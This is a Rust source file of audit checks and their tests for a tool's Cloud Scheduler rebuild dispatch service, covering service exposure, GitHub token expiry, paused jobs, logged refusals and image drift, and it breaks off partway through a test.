//! Scheduled rebuilds through Cloud Scheduler: the dispatch service stays private and runs the
//! kill switch's image, every app with Cloud Scheduler rebuilds has a GitHub token that is not
//! about to expire, the apps' jobs are enabled, the dispatch service has not refused an app's
//! rebuilds since its last accepted one or its newest token, and the jobs of all zcd projects
//! stay within the free ones.

use std::collections::{BTreeMap, BTreeSet};

use crate::killswitch_image::{KILLSWITCH_PACKAGE, KILLSWITCH_REGION, SYSTEM_REPOSITORY};
use crate::ks_state::Timestamp;
use crate::ports::{
    DISPATCH_EVENTS_MAX, DISPATCH_LOG_PAGES, DispatchRefusal, DispatchedAfter, Ingress, JobState,
    ProjectId, SchedulerJob,
};
use crate::reconcile::down::check_app;
use crate::reconcile::init::{PUBLIC_MEMBERS, ROLE_RUN_INVOKER};
use crate::reconcile::schedule::{
    self as dispatch, ANNOTATION_EXPIRES, ANNOTATION_REPO, DISPATCH_REGION, DISPATCH_SERVICE,
    FREE_JOBS, TOKEN_WARN_DAYS,
};
use crate::redact;

use super::services::{killswitch, resource};
use super::snapshot::{RefusedApp, ServiceView, Snapshot};
use super::{
    Checked, DISPATCH_APPS_MAX, DISPATCH_LOG_WINDOW, Finding, Outcome, Profile, RuleId, SkipReason,
};

/// Run it yourself: the token never passes through a chat.
fn set_token_fix(app: &str) -> String {
    format!(
        "create a new fine-grained token and run `zcd ci --set-github-token` yourself, in your \
         own terminal in the repository of {app} (never paste the token into a chat)"
    )
}

pub(super) fn public_dispatch(snapshot: &Snapshot) -> Checked {
    let services = snapshot.services.get()?;
    let Some(view) = services
        .iter()
        .find(|view| dispatch::is_dispatch(&view.service.name))
    else {
        return Ok(Vec::new());
    };
    let name = &view.service.name;
    let project = &name.project;
    let finding = |message: String, fix: String| {
        Finding::new(RuleId::PublicDispatch, resource(name), message, fix).about(DISPATCH_SERVICE)
    };
    let mut findings = Vec::new();
    if view.service.ingress != Ingress::Internal {
        findings.push(finding(
            "accepts requests from outside the project: it must be internal, so only Cloud \
             Scheduler reaches it"
                .to_owned(),
            format!(
                "run `zcd ci` in the repository of an app with scheduled rebuilds (it closes the \
                 service again), or `gcloud run services update {DISPATCH_SERVICE} --ingress \
                 internal --region {DISPATCH_REGION} --project {project}`"
            ),
        ));
    }
    let invokers = match snapshot.dispatch_invokers.get() {
        Ok(invokers) => invokers,
        // The ingress finding stands even when the IAM policy could not be read.
        Err(outcome) if findings.is_empty() => return Err(outcome),
        Err(_) => return Ok(findings),
    };
    // Only the jobs' identity may invoke it: anyone else can start production rebuilds.
    let scheduler = dispatch::account(project, dispatch::SA_SCHEDULER)
        .member()
        .0;
    for member in invokers
        .iter()
        .flatten()
        .filter(|member| **member != scheduler)
    {
        let who = if PUBLIC_MEMBERS.contains(&member.as_str()) {
            "anyone"
        } else {
            "it"
        };
        findings.push(finding(
            format!(
                "{member} holds {ROLE_RUN_INVOKER}: {who} can start the apps' production \
                 rebuilds; only {} may",
                scheduler.trim_start_matches("serviceAccount:")
            ),
            format!(
                "run `zcd ci` in the repository of an app with scheduled rebuilds, or `gcloud run \
                 services remove-iam-policy-binding {DISPATCH_SERVICE} --member {} --role \
                 {ROLE_RUN_INVOKER} --region {DISPATCH_REGION} --project {project}`{}",
                redact::member_for_command(member),
                redact::member_note(
                    member,
                    &format!(
                        "gcloud run services get-iam-policy {DISPATCH_SERVICE} --region \
                         {DISPATCH_REGION} --project {project}"
                    )
                )
            ),
        ));
    }
    Ok(findings)
}

pub(super) fn dispatch_token(snapshot: &Snapshot) -> Checked {
    let jobs = snapshot.scheduler_jobs.get()?;
    let tokens = snapshot.dispatch_tokens.get()?;
    let mut apps: BTreeSet<String> = jobs
        .iter()
        .filter_map(|job| dispatch::job_app(&snapshot.project, job))
        .collect();
    if let Some(manifest) = snapshot.local.manifest.as_ref()
        && manifest
            .project
            .as_deref()
            .is_none_or(|id| id == snapshot.project.as_str())
        && !manifest.deploy.cloud_schedule().is_empty()
    {
        apps.insert(manifest.name.clone());
    }
    let mut findings = Vec::new();
    for app in &apps {
        let secret = format!("secret {}", dispatch::token_secret_id(app));
        let Some(annotations) = tokens.get(app) else {
            findings.push(Finding::new(
                RuleId::DispatchToken,
                secret,
                format!(
                    "{app} schedules rebuilds through Cloud Scheduler, but has no GitHub token: \
                     every scheduled rebuild is refused"
                ),
                set_token_fix(app),
            ));
            continue;
        };
        let Some(date) = annotations.get(ANNOTATION_EXPIRES) else {
            continue;
        };
        match dispatch::days_until(date, snapshot.now) {
            Some(days) if days < 0 => findings.push(Finding::new(
                RuleId::DispatchToken,
                secret,
                format!(
                    "the GitHub token of {app} expired on {date}: every scheduled rebuild is \
                     refused"
                ),
                set_token_fix(app),
            )),
            Some(days) if days <= TOKEN_WARN_DAYS => findings.push(Finding::new(
                RuleId::DispatchToken,
                secret,
                format!(
                    "the GitHub token of {app} expires on {date}, in {days} day(s): scheduled \
                     rebuilds stop then"
                ),
                set_token_fix(app),
            )),
            _ => {}
        }
    }
    Ok(findings)
}

pub(super) fn scheduler_jobs(snapshot: &Snapshot) -> Checked {
    let counts = snapshot.scheduler_counts.get()?;
    let total: usize = counts.iter().map(|(_, count)| count).sum();
    if total <= FREE_JOBS {
        return Ok(Vec::new());
    }
    Ok(vec![Finding::new(
        RuleId::SchedulerJobs,
        "Cloud Scheduler jobs of the zcd projects",
        format!(
            "{total} jobs in the zcd projects, every location ({}): Cloud Scheduler bills every \
             job per day, and only {FREE_JOBS} jobs per billing account are free; each further \
             job costs $0.10 per 31 days ($0.003 a day; a paused job counts too). Jobs of non-zcd \
             projects on the same billing account count too",
            dispatch::job_counts_text(counts)
        ),
        "drop entries from [deploy].schedule (or set scheduler = \"github\") in zcd.toml and run \
         `zcd ci`, or delete jobs you no longer need",
    )])
}

pub(super) fn scheduler_paused(snapshot: &Snapshot) -> Checked {
    let jobs = snapshot.scheduler_jobs.get()?;
    let project = &snapshot.project;
    let mut findings = Vec::new();
    for job in jobs {
        let Some(app) = dispatch::job_app(project, job) else {
            continue;
        };
        let id = &job.name.job;
        let location = &job.name.location;
        let resume = format!(
            "`gcloud scheduler jobs resume {id} --location {location} --project {project}`"
        );
        let (message, fix) = match job.state {
            JobState::Paused => (
                format!(
                    "the Cloud Scheduler job {id} of {app} is paused: its scheduled rebuilds do \
                     not run, and Cloud Scheduler still counts it as a billed job"
                ),
                format!("resume it with {resume} (`zcd ci` leaves a pause alone)"),
            ),
            JobState::Disabled => (
                format!(
                    "Google disabled the Cloud Scheduler job {id} of {app} (state DISABLED, e.g. \
                     after billing was unlinked and linked again): its scheduled rebuilds do not \
                     run"
                ),
                format!(
                    "resume it with {resume}; if that fails, delete it (`gcloud scheduler jobs \
                     delete {id} --location {location} --project {project}`) and run `zcd ci` in \
                     the repository of {app} to create it again"
                ),
            ),
            JobState::UpdateFailed => (
                format!(
                    "the last update of the Cloud Scheduler job {id} of {app} failed \
                     (UPDATE_FAILED): it may not run until an update succeeds"
                ),
                format!("run `zcd ci` in the repository of {app} (it writes the job again)"),
            ),
            JobState::Enabled | JobState::Unspecified => continue,
        };
        findings.push(Finding::new(
            RuleId::SchedulerPaused,
            format!("Cloud Scheduler job {id} ({location})"),
            message,
            fix,
        ));
    }
    Ok(findings)
}

/// What a refusal says, and its fix, from the logged reason and status. The texts are zcd's
/// own: anyone who may write log entries in the project could have written the entry, so only
/// its numeric status reaches the output.
fn refusal_text(
    project: &ProjectId,
    refusal: &DispatchRefusal,
    app: &str,
    repo: &str,
    days: u64,
) -> (String, String) {
    let set_token = set_token_fix(app);
    let secret = dispatch::token_secret_id(app);
    let run_ci = format!("run `zcd ci` in the repository of {app}");
    match (refusal.reason.as_deref(), refusal.http_status) {
        (Some("github-refused"), Some(401)) => (
            "GitHub answered 401: the token is wrong, expired or revoked".to_owned(),
            set_token,
        ),
        (Some("github-refused"), Some(403)) => (
            format!(
                "GitHub answered 403: the token lacks the permission Actions: Read and write on \
                 {repo}"
            ),
            format!(
                "on GitHub, give the token the permission Actions: Read and write on {repo}; or \
                 {set_token}"
            ),
        ),
        (Some("github-refused"), Some(404)) => (
            format!("GitHub answered 404: the token does not see {repo} or its workflow"),
            format!(
                "give the token access to {repo} and commit the workflow on the default branch; \
                 or {set_token}"
            ),
        ),
        (Some("github-refused"), Some(422)) => (
            "GitHub answered 422: the workflow is disabled, the branch is missing, or its \
             workflow has no `trigger` input"
                .to_owned(),
            format!(
                "enable the workflow in the repository's Actions tab if it is disabled; \
                 otherwise {run_ci}, then commit the workflow on the branch it deploys"
            ),
        ),
        (Some("github-refused" | "repository-moved"), Some(code @ 300..=399)) => (
            format!("GitHub answered {code}: the repository was renamed or moved"),
            format!("point the app's checkout at the new repository, then {set_token}"),
        ),
        (Some("github-refused"), Some(code)) => (format!("GitHub answered {code}"), set_token),
        (Some("no-token-secret"), _) => (
            format!("the token secret {secret} does not exist"),
            set_token,
        ),
        (Some("secret-access-denied"), _) => (
            format!("{DISPATCH_SERVICE} may not read the token secret {secret}"),
            format!("{run_ci} (it grants that access)"),
        ),
        (Some("secret-version-unusable"), _) => (
            format!("the token version that {secret} names is disabled or destroyed"),
            format!("{set_token}, then {run_ci}"),
        ),
        (Some("secret-refused"), Some(code)) => (
            format!("Secret Manager answered {code} to reading the token secret {secret}"),
            run_ci,
        ),
        (Some("bad-annotations"), _) => (
            format!(
                "the token secret {secret} lacks the repository, workflow or branch zcd stores \
                 with it"
            ),
            set_token,
        ),
        (Some("bad-token-secret"), _) => (
            format!("the token stored in {secret} is empty or malformed"),
            set_token,
        ),
        _ => (
            "refused for a reason this zcd does not know".to_owned(),
            format!(
                "read the refusals in the log of {DISPATCH_SERVICE} ({}); usually {set_token}",
                read_refusals_command(project, days, "--limit 5")
            ),
        ),
    }
}

/// `true` for the refusals that storing a new token fixes: GitHub refusing the token (401, 403,
/// 404, a moved repository) and a missing, unusable or malformed token secret. A 422 (a
/// disabled workflow, or one without the `trigger` input) or no access to the secret stays
/// until it is fixed.
fn token_fixes(refusal: &DispatchRefusal) -> bool {
    match (refusal.reason.as_deref(), refusal.http_status) {
        (Some("github-refused"), Some(status)) => {
            matches!(status, 300..=399 | 401 | 403 | 404)
        }
        (Some("repository-moved"), _) => true,
        (
            Some(
                "no-token-secret"
                | "secret-version-unusable"
                | "bad-annotations"
                | "bad-token-secret",
            ),
            _,
        ) => true,
        _ => false,
    }
}

/// `gcloud logging read` of the refusals in the log of the dispatch service over `days`, with
/// the extra flags `flags`.
fn read_refusals_command(project: &ProjectId, days: u64, flags: &str) -> String {
    format!(
        "`gcloud logging read 'resource.labels.service_name=\"{DISPATCH_SERVICE}\" AND \
         jsonPayload.result=\"refused\"' --freshness {days}d {flags} --project {project}`"
    )
}

/// `owner/name` in GitHub's characters.
fn is_slug(slug: &str) -> bool {
    let part = |part: &str| {
        (1..=100).contains(&part.len())
            && part
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.'))
    };
    slug.split_once('/')
        .is_some_and(|(owner, name)| part(owner) && part(name))
}

pub(super) fn dispatch_refused(snapshot: &Snapshot) -> Checked {
    let Some(view) = snapshot.dispatch_log.get()? else {
        return Ok(Vec::new());
    };
    let log = &view.log;
    if log.truncated && log.refusals.is_empty() {
        return Err(Outcome::Unknown {
            message: format!(
                "Cloud Logging stopped searching the log of {DISPATCH_SERVICE} before it returned \
                 an entry; run `zcd audit` again"
            ),
        });
    }
    let project = &snapshot.project;
    let days = DISPATCH_LOG_WINDOW.as_secs() / 86_400;
    // The apps that still have a Cloud Scheduler job, each with its first job, when the jobs are
    // known: the refusals of an app removed since stopped with its jobs.
    let scheduled: Option<BTreeMap<String, &SchedulerJob>> =
        snapshot.scheduler_jobs.ok().map(|jobs| {
            let mut apps = BTreeMap::new();
            for job in jobs {
                if let Some(app) = dispatch::job_app(project, job) {
                    apps.entry(app).or_insert(job);
                }
            }
            apps
        });
    // The refusals of each app, and apart those that name no app: a request body that is not
    // zcd's (the dispatch service refuses it before it knows the app), or a name that is no app's.
    let mut by_app: BTreeMap<&str, Vec<&DispatchRefusal>> = BTreeMap::new();
    let mut no_app: Vec<&DispatchRefusal> = Vec::new();
    for refusal in &log.refusals {
        match refusal.app.as_deref().filter(|app| check_app(app).is_ok()) {
            None => no_app.push(refusal),
            Some(app)
                if scheduled
                    .as_ref()
                    .is_some_and(|apps| !apps.contains_key(app)) => {}
            Some(app) => by_app.entry(app).or_default().push(refusal),
        }
    }
    // The read stopped at its cap: the counts are lower bounds.
    let count = |refusals: &[&DispatchRefusal]| {
        if log.truncated {
            format!("at least {}", refusals.len())
        } else {
            refusals.len().to_string()
        }
    };
    let mut findings = Vec::new();
    for (&app, refusals) in &by_app {
        let Some(latest) = refusals.iter().copied().max_by_key(|refusal| refusal.at) else {
            continue;
        };
        let after = match view.apps.get(app) {
            // Accepted since: over.
            Some(RefusedApp {
                accepted: DispatchedAfter::At(at),
                ..
            }) if *at > latest.at => continue,
            // A new token was stored after a refusal that a new token fixes: taken as fixed
            // until the next scheduled run tells. Other causes (a missing `trigger` input, no
            // access to the secret) stay reported.
            Some(RefusedApp {
                token_added: Some(added),
                ..
            }) if *added > latest.at && token_fixes(latest) => continue,
            Some(RefusedApp {
                accepted: DispatchedAfter::Unknown,
                ..
            }) => "Cloud Logging stopped searching before it found an accepted one after it (run \
                   `zcd audit` again)"
                .to_owned(),
            Some(_) => "None was accepted after it".to_owned(),
            None => format!(
                "Whether one was accepted after it was not checked: zcd checks the \
                 {DISPATCH_APPS_MAX} apps with the newest refusals"
            ),
        };
        // The repository stored with the token. The one the log entry names is shown only when
        // no token names one: anyone who may write log entries could have written it.
        let repo = snapshot
            .dispatch_tokens
            .ok()
            .and_then(|tokens| tokens.get(app))
            .and_then(|annotations| annotations.get(ANNOTATION_REPO))
            .map(String::as_str)
            .filter(|repo| is_slug(repo))
            .or_else(|| latest.repo.as_deref().filter(|repo| is_slug(repo)));
        let (cause, fix) =
            refusal_text(project, latest, app, repo.unwrap_or("the repository"), days);
        let run_now = scheduled
            .as_ref()
            .and_then(|apps| apps.get(app))
            .map_or_else(String::new, |job| {
                format!(
                    " (to run one now: `gcloud scheduler jobs run {} --location {} --project \
                     {project}`)",
                    job.name.job, job.name.location
                )
            });
        let resource = match repo {
            Some(repo) => format!("scheduled rebuilds of {app} ({repo})"),
            None => format!("scheduled rebuilds of {app}"),
        };
        findings.push(
            Finding::new(
                RuleId::DispatchRefused,
                resource,
                format!(
                    "{DISPATCH_SERVICE} refused {} scheduled rebuild(s) of {app} in the last \
                     {days} days, the latest at {}: {cause}. {after}. Cloud Scheduler still shows \
                     these runs as successful",
                    count(refusals),
                    Timestamp::from_system_time(latest.at)
                ),
                format!(
                    "{fix}; the warning clears with the next accepted scheduled rebuild, or once \
                     a new token is stored (the next scheduled run then tells whether it \
                     works){run_now}"
                ),
            )
            .about(app),
        );
    }
    if let Some(latest) = no_app.iter().map(|refusal| refusal.at).max() {
        findings.push(Finding::new(
            RuleId::DispatchRefused,
            format!("requests to {DISPATCH_SERVICE}"),
            format!(
                "{DISPATCH_SERVICE} refused {} scheduled request(s) in the last {days} days that \
                 name no zcd app, the latest at {}: the request body was not zcd's \
                 `{{\"app\": \"<name>\"}}`. Cloud Scheduler still shows these runs as successful",
                count(&no_app),
                Timestamp::from_system_time(latest)
            ),
            format!(
                "run `zcd ci` in the repository of each app with Cloud Scheduler rebuilds: it \
                 rewrites the bodies of the app's jobs (to list them: `gcloud scheduler jobs list \
                 --location {DISPATCH_REGION} --project {project}`); the warning clears {days} \
                 days after the last such refusal"
            ),
        ));
    }
    // Never a clean pass for the apps the read did not reach.
    if log.truncated
        && let Some(oldest) = log.refusals.iter().map(|refusal| refusal.at).min()
    {
        findings.push(Finding::new(
            RuleId::DispatchRefused,
            format!("the log of {DISPATCH_SERVICE}"),
            format!(
                "the read of its refusals stopped after {DISPATCH_LOG_PAGES} pages with more left \
                 ({} read, at most {DISPATCH_EVENTS_MAX}): refusals before {} were not read, so \
                 an app refused only before then is not reported here",
                log.refusals.len(),
                Timestamp::from_system_time(oldest)
            ),
            format!(
                "fix the apps reported here and run `zcd audit` again; to read every refusal: {}",
                read_refusals_command(
                    project,
                    days,
                    "--format 'value(timestamp, jsonPayload.app, jsonPayload.reason)'"
                )
            ),
        ));
    }
    Ok(findings)
}

/// The digest the kill switch runs: from its image reference, or the tag of that reference
/// looked up in the observed `zcd-system` repository.
fn killswitch_digest(snapshot: &Snapshot, image: &str) -> Result<Option<String>, Outcome> {
    if let Some((_, digest)) = image.rsplit_once('@') {
        return Ok(Some(digest.to_owned()));
    }
    let Some((_, tag)) = image.rsplit_once(':').filter(|(_, tag)| !tag.contains('/')) else {
        return Ok(None);
    };
    let repositories = snapshot.repositories.get()?;
    Ok(repositories
        .iter()
        .filter(|view| {
            view.repository.name.repository == SYSTEM_REPOSITORY
                && view.repository.name.location == KILLSWITCH_REGION
        })
        .flat_map(|view| view.images.iter())
        .find(|found| found.package == KILLSWITCH_PACKAGE && found.tags.iter().any(|t| t == tag))
        .map(|found| found.digest.clone()))
}

pub(super) fn dispatch_image(snapshot: &Snapshot) -> Checked {
    if snapshot.profile == Profile::Ci {
        return Err(Outcome::Skipped {
            reason: SkipReason::Perm,
            message: format!("the CI identity reads no {SYSTEM_REPOSITORY} repository"),
        });
    }
    let services = snapshot.services.get()?;
    let image_of = |found: Option<&ServiceView>| found.and_then(|view| view.service.image.clone());
    let dispatch = services
        .iter()
        .find(|view| dispatch::is_dispatch(&view.service.name));
    let (Some(running), Some(killswitch)) = (image_of(dispatch), image_of(killswitch(services)))
    else {
        return Ok(Vec::new());
    };
    let Some(digest) = killswitch_digest(snapshot, &killswitch)? else {
        return Err(Outcome::Skipped {
            reason: SkipReason::NotApplicable,
            message: format!("the digest of the kill-switch image {killswitch} is not known"),
        });
    };
    let project = &snapshot.project;
    let wanted = dispatch::dispatch_image(project, &digest);
    if running == wanted {
        return Ok(Vec::new());
    }
    Ok(vec![
        Finding::new(
            RuleId::DispatchImage,
            format!("service {DISPATCH_SERVICE} ({DISPATCH_REGION})"),
            format!(
                "runs {running}, but the kill switch runs {killswitch} ({digest}): {SYSTEM_REPOSITORY} \
                 keeps only 2 image versions, and once its image is cleaned up {DISPATCH_SERVICE} \
                 cannot start and scheduled rebuilds stop"
            ),
            format!(
                "run `zcd init --project {project}` (it moves {DISPATCH_SERVICE} to the kill \
                 switch's image)"
            ),
        )
        .about(DISPATCH_SERVICE),
    ])
}

#[cfg(test)]
mod tests {
    use std::collections::BTreeMap;

    use super::super::fixtures::{
        assert_findings, assert_pass, assert_skipped_perm, clean, project_id, static_manifest,
    };
    use super::super::snapshot::DispatchView;
    use super::super::snapshot::{Observed, ServiceView};
    use super::*;
    use crate::ports::{DispatchLog, ProjectId, SchedulerJob, Service, TemplateSummary};

    fn job(app: &str, index: usize) -> SchedulerJob {
        let spec = dispatch::job_spec(
            &project_id(),
            app,
            index,
            "17 2 * * 3",
            "https://zcd-dispatch-abc.a.run.app",
        );
        SchedulerJob {
            name: dispatch::job_name(&project_id(), app, index),
            description: spec.description,
            schedule: spec.schedule,
            time_zone: spec.time_zone,
            http: Some(spec.http),
            retry: Some(spec.retry),
            attempt_deadline: Some(spec.attempt_deadline),
            state: JobState::Enabled,
        }
    }

    fn with_dispatch(snapshot: &mut Snapshot, ingress: Ingress) {
        let Observed::Ok(services) = &mut snapshot.services else {
            panic!("services")
        };
        services.retain(|view| !dispatch::is_dispatch(&view.service.name));
        services.push(ServiceView {
            service: Service {
                name: dispatch::dispatch_service(&project_id()),
                ingress,
                labels: dispatch::dispatch_labels(),
                uri: Some("https://zcd-dispatch-abc.a.run.app".into()),
                latest_ready_revision: Some("zcd-dispatch-00001-abc".into()),
                scaling: Default::default(),
                traffic: Vec::new(),
                image: Some("img".into()),
                sidecars: Vec::new(),
                unexpected_containers: Vec::new(),
            },
            template: Some(TemplateSummary {
                service_account: Some(
                    dispatch::account(&project_id(), dispatch::SA_DISPATCH).email(),
                ),
                ..dispatch::dispatch_summary(&project_id(), "img")
            }),
        });
        snapshot.dispatch_invokers = Observed::Ok(Some(vec![
            dispatch::account(&project_id(), dispatch::SA_SCHEDULER)
                .member()
                .0,
        ]));
    }

    #[test]
    fn public_dispatch_bad_and_good() {
        let mut snapshot = clean();
        assert_pass(RuleId::PublicDispatch, &snapshot);
        with_dispatch(&mut snapshot, Ingress::Internal);
        assert_pass(RuleId::PublicDispatch, &snapshot);
        // The dispatch service is no app: zcd-run, the home region and Hosting do not apply.
        for rule in [
            RuleId::RuntimeSa,
            RuleId::Region,
            RuleId::EgressBilledRegion,
            RuleId::MaxInstances,
            RuleId::MinInstances,
        ] {
            assert_pass(rule, &snapshot);
        }

        with_dispatch(&mut snapshot, Ingress::All);
        let scheduler = dispatch::account(&project_id(), dispatch::SA_SCHEDULER)
            .member()
            .0;
        snapshot.dispatch_invokers = Observed::Ok(Some(vec![
            "allUsers".into(),
            "user:someone@example.com".into(),
            scheduler,
        ]));
        let findings = assert_findings(RuleId::PublicDispatch, &snapshot, 3);
        assert!(
            findings[0].fix.contains("--ingress internal"),
            "{findings:?}"
        );
        assert!(findings[1].message.contains("allUsers"), "{findings:?}");
        assert!(
            findings[2]
                .message
                .contains("user:someone@example.com holds"),
            "{findings:?}"
        );
        assert!(
            findings[2].fix.contains("--member user:EMAIL --role")
                && findings[2].fix.contains(
                    "(EMAIL: the address of user:so…@example.com, in full in `gcloud run \
                     services get-iam-policy zcd-dispatch"
                ),
            "{findings:?}"
        );
        // About the dispatch service: shown in a deploy, never fatal for an app.
        assert!(findings.iter().all(|f| f.about_other_service("blog")));
        // The ingress finding stands without the IAM policy.
        snapshot.dispatch_invokers = Observed::Denied("CI".into());
        assert_findings(RuleId::PublicDispatch, &snapshot, 1);
        // `deleted:` members of a removed account are findings too: they name no identity.
        with_dispatch(&mut snapshot, Ingress::Internal);
        snapshot.dispatch_invokers = Observed::Ok(Some(vec![
            "deleted:serviceAccount:x@zcd-home-4f2a1c.iam.gserviceaccount.com?uid=1".into(),
        ]));
        assert_findings(RuleId::PublicDispatch, &snapshot, 1);
        let mut snapshot = clean();
        with_dispatch(&mut snapshot, Ingress::Internal);
        snapshot.dispatch_invokers = Observed::Denied("CI".into());
        assert_skipped_perm(RuleId::PublicDispatch, &snapshot);
    }

    #[test]
    fn dispatch_token_bad_and_good() {
        let mut snapshot = clean();
        assert_pass(RuleId::DispatchToken, &snapshot);
        // A job of `notes` and no token for it.
        snapshot.scheduler_jobs = Observed::Ok(vec![job("notes", 1)]);
        let findings = assert_findings(RuleId::DispatchToken, &snapshot, 1);
        assert!(findings[0].resource.contains("zcd-notes-github-dispatch"));
        assert!(findings[0].fix.contains("yourself, in your own terminal"));
        // The local app schedules through Cloud Scheduler but has no job yet.
        let mut manifest = static_manifest();
        manifest.deploy.schedule = vec!["17 2 * * 3".into()];
        snapshot.local.manifest = Some(manifest);
        snapshot.dispatch_tokens = Observed::Ok(BTreeMap::from([(
            "notes".to_owned(),
            dispatch::token_annotations("Firsak/notes", "main", Some("2027-01-01")),
        )]));
        let findings = assert_findings(RuleId::DispatchToken, &snapshot, 1);
        assert!(
            findings[0].message.starts_with("blog schedules"),
            "{findings:?}"
        );
        // Expiring soon (NOW is 2026-11-10) and expired.
        snapshot.dispatch_tokens = Observed::Ok(BTreeMap::from([
            (
                "notes".to_owned(),
                dispatch::token_annotations("Firsak/notes", "main", Some("2026-11-20")),
            ),
            (
                "blog".to_owned(),
                dispatch::token_annotations("Firsak/blog", "main", Some("2026-11-01")),
            ),
        ]));
        let findings = assert_findings(RuleId::DispatchToken, &snapshot, 2);
        assert!(findings[0].message.contains("expired on 2026-11-01"));
        assert!(findings[1].message.contains("in 10 day(s)"));
        // Far away or without an expiry date: fine.
        snapshot.dispatch_tokens = Observed::Ok(BTreeMap::from([
            (
                "notes".to_owned(),
                dispatch::token_annotations("Firsak/notes", "main", Some("2026-11-25")),
            ),
            (
                "blog".to_owned(),
                dispatch::token_annotations("Firsak/blog", "main", None),
            ),
        ]));
        assert_pass(RuleId::DispatchToken, &snapshot);
        snapshot.scheduler_jobs = Observed::Denied("CI".into());
        assert_skipped_perm(RuleId::DispatchToken, &snapshot);
    }

    #[test]
    fn scheduler_paused_bad_and_good() {
        let mut snapshot = clean();
        let mut jobs = vec![
            job("blog", 1),
            job("blog", 2),
            job("notes", 1),
            job("notes", 2),
        ];
        snapshot.scheduler_jobs = Observed::Ok(jobs.clone());
        assert_pass(RuleId::SchedulerPaused, &snapshot);
        jobs[1].state = JobState::Paused;
        jobs[2].state = JobState::Disabled;
        jobs[3].state = JobState::UpdateFailed;
        // A paused job of another tool is not zcd's business.
        let mut other = job("blog", 3);
        other.name.job = "nightly-export".into();
        other.state = JobState::Paused;
        jobs.push(other);
        snapshot.scheduler_jobs = Observed::Ok(jobs);
        let findings = assert_findings(RuleId::SchedulerPaused, &snapshot, 3);
        assert!(findings[0].message.contains("zcd-blog-2 of blog is paused"));
        assert!(
            findings[0]
                .fix
                .contains("gcloud scheduler jobs resume zcd-blog-2 --location us-central1"),
            "{findings:?}"
        );
        assert!(findings[1].message.contains("DISABLED"), "{findings:?}");
        assert!(findings[1].fix.contains("run `zcd ci`"), "{findings:?}");
        assert!(
            findings[2].message.contains("UPDATE_FAILED"),
            "{findings:?}"
        );
        snapshot.scheduler_jobs = Observed::Denied("CI".into());
        assert_skipped_perm(RuleId::SchedulerPaused, &snapshot);
    }

    #[test]
    fn dispatch_image_bad_and_good() {
        use super::super::fixtures::killswitch_view;
        use super::super::snapshot::RepositoryView;
        use crate::killswitch_image::{image_ref, system_repository};
        use crate::ports::{DockerImage, Repository};

        let digest = format!("sha256:{}", "4f".repeat(32));
        let mut snapshot = clean();
        // Without the dispatch service there is nothing to compare.
        assert_pass(RuleId::DispatchImage, &snapshot);
        let ks_image = image_ref(&project_id(), "src-0123456789ab").to_string();
        killswitch_view(&mut snapshot).service.image = Some(ks_image.clone());
        let Observed::Ok(repositories) = &mut snapshot.repositories else {
            panic!("repositories")
        };
        repositories.push(RepositoryView {
            repository: Repository {
                name: system_repository(&project_id()),
                size_bytes: 50_000_000,
                cleanup: None,
            },
            images: vec![DockerImage {
                package: KILLSWITCH_PACKAGE.into(),
                digest: digest.clone(),
                tags: vec!["src-0123456789ab".into()],
                size_bytes: 50_000_000,
                uploaded_at: std::time::UNIX_EPOCH,
            }],
        });
        with_dispatch(&mut snapshot, Ingress::Internal);
        let set_dispatch_image = |snapshot: &mut Snapshot, image: String| {
            let Observed::Ok(services) = &mut snapshot.services else {
                panic!("services")
            };
            let view = services
                .iter_mut()
                .find(|view| dispatch::is_dispatch(&view.service.name))
                .expect("dispatch");
            view.service.image = Some(image);
        };
        set_dispatch_image(
            &mut snapshot,
            dispatch::dispatch_image(&project_id(), &digest),
        );
        assert_pass(RuleId::DispatchImage, &snapshot);
        // An older digest: a warning with the command that moves it.
        set_dispatch_image(
            &mut snapshot,
            dispatch::dispatch_image(&project_id(), "sha256:00"),
        );
        let findings = assert_findings(RuleId::DispatchImage, &snapshot, 1);
        assert!(findings[0].message.contains(&ks_image), "{findings:?}");
        assert!(
            findings[0]
                .fix
                .contains("zcd init --project zcd-home-4f2a1c"),
            "{findings:?}"
        );
        assert!(findings[0].about_other_service("blog"));
        // The CI identity reads no zcd-system: skipped, never a guess.
        snapshot.profile = Profile::Ci;
        assert_skipped_perm(RuleId::DispatchImage, &snapshot);
    }

    /// `minutes` before NOW.
    fn ago(minutes: u64) -> std::time::SystemTime {
        use super::super::fixtures::NOW;
        std::time::UNIX_EPOCH + std::time::Duration::from_secs(NOW - minutes * 60)
    }

    /// A refusal of `app` `minutes` before NOW.
    fn refusal(
        app: Option<&str>,
        minutes: u64,
        reason: Option<&str>,
        status: Option<u16>,
    ) -> DispatchRefusal {
        DispatchRefusal {
            at: ago(minutes),
            app: app.map(str::to_owned),
            repo: None,
            reason: reason.map(str::to_owned),
            http_status: status,
        }
    }

    fn refused(app: &str, minutes: u64, status: u16) -> DispatchRefusal {
        refusal(Some(app), minutes, Some("github-refused"), Some(status))
    }

    /// What followed an app's latest refusal: nothing accepted, no new token.
    fn checked() -> RefusedApp {
        RefusedApp {
            accepted: DispatchedAfter::None,
            token_added: None,
        }
    }

    fn log(
        refusals: Vec<DispatchRefusal>,
        truncated: bool,
        apps: &[(&str, RefusedApp)],
    ) -> Observed<Option<DispatchView>> {
        Observed::Ok(Some(DispatchView {
            log: DispatchLog {
                refusals,
                truncated,
            },
            apps: apps
                .iter()
                .map(|(app, followup)| ((*app).to_owned(), *followup))
                .collect(),
        }))
    }

    #[test]
    fn dispatch_refused_bad_and_good() {
        let mut snapshot = clean();
        // No dispatch service: nothing was read, nothing to report.
        assert_pass(RuleId::DispatchRefused, &snapshot);
        snapshot.dispatch_log = log(Vec::new(), false, &[]);
        assert_pass(RuleId::DispatchRefused, &snapshot);

        snapshot.scheduler_jobs = Observed::Ok(vec![job("notes", 1), job("blog", 1)]);
        snapshot.dispatch_tokens = Observed::Ok(BTreeMap::from([(
            "notes".to_owned(),
            dispatch::token_annotations("Firsak/notes", "main", Some("2027-01-01")),
        )]));
        // `notes`: a revoked token, refused three times, none accepted after the latest. `blog`:
        // a token without the Actions permission on the repository the refusal names.
        let mut blog = refused("blog", 90, 403);
        blog.repo = Some("Firsak/blog-src".into());
        snapshot.dispatch_log = log(
            vec![
                refused("notes", 60, 401),
                blog.clone(),
                refused("notes", 24 * 60 + 60, 401),
                refused("notes", 3 * 24 * 60, 404),
            ],
            false,
            &[("notes", checked()), ("blog", checked())],
        );
        let findings = assert_findings(RuleId::DispatchRefused, &snapshot, 2);
        let (blog_finding, notes) = (&findings[0], &findings[1]);
